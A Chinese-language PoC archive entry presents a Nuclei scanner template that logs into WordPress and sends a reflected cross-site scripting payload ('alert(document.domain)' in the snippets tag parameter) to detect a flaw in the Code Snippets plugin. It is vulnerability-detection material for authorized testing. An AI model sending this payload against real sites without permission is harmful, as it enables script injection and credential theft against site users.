---
title: 'wp-code-snippets-xss: WordPress Code Snippets - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Code Snippets
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-code-snippets-xss.yaml
biupoc_url: https://poc.biu.life/ti/LBVjqv6Ay24W-QNJ_pvQ-oxMmNmVjD0-fb9exo4ZPZxTvg7xDilBdkEuGjGMf7bBLVifEvz5MAJzu1SSX6YhQiGhw-hWCtAtazPFBupcYcCn6vnN
references:
- https://patchstack.com/database/wordpress/plugin/code-snippets/vulnerability/wordpress-code-snippets-plugin-2-14-3-authenticated-reflected-cross-site-scripting-xss-vulnerability
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-code-snippets-cross-site-scripting-2-6-1
- https://wpscan.com/plugin/code-snippets/
- https://www.securify.nl/advisory/cross-site-scripting-in-code-snippets-wordpress-plugin/
- https://seclists.org/fulldisclosure/2016/Jul/60
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-code-snippets-xss.yaml
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-code-snippets-cross-site-scripting-2-6-1/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-coder/wp-coder-code-snippets-html-css-js-and-php-injection-360-cross-site-request-forgery-to-stored-cross-site-scripting
---

# wp-code-snippets-xss: WordPress Code Snippets - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LBVjqv6Ay24W-QNJ_pvQ-oxMmNmVjD0-fb9exo4ZPZxTvg7xDilBdkEuGjGMf7bBLVifEvz5MAJzu1SSX6YhQiGhw-hWCtAtazPFBupcYcCn6vnN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Code Snippets
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Code Snippets plugin contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: wp-code-snippets-xss

info:
  name: WordPress Code Snippets - Cross-Site Scripting
  author: dhiyaneshDK
  severity: medium
  description: WordPress Code Snippets plugin contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://www.securify.nl/en/advisory/cross-site-scripting-in-code-snippets-wordpress-plugin/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: wordpress,xss,wp-plugin,authenticated,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/admin.php?page=snippets&tag=</script><script>alert(document.domain)</script> HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '</script><script>alert(document.domain)</script>'
          - 'toplevel_page_snippets'
          - 'Search results in tag'
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 490a0046304402202768b557c69dc2c9d33c33810c541f682bdecac4f0c9ad7ee5bb5ccd986fa6db0220345abeea1afea168f39efab7313bede3c3793929510b6d01327f32bd104bc972:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-code-snippets-xss-wordpress-code-snippets-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-code-snippets-xss-wordpress-code-snippets-cross-site-scripting.yaml)


## 参考链接

- https://patchstack.com/database/wordpress/plugin/code-snippets/vulnerability/wordpress-code-snippets-plugin-2-14-3-authenticated-reflected-cross-site-scripting-xss-vulnerability
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-code-snippets-cross-site-scripting-2-6-1
- https://wpscan.com/plugin/code-snippets/
- https://www.securify.nl/advisory/cross-site-scripting-in-code-snippets-wordpress-plugin/
- https://seclists.org/fulldisclosure/2016/Jul/60
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-code-snippets-xss.yaml
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-code-snippets-cross-site-scripting-2-6-1/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-coder/wp-coder-code-snippets-html-css-js-and-php-injection-360-cross-site-request-forgery-to-stored-cross-site-scripting
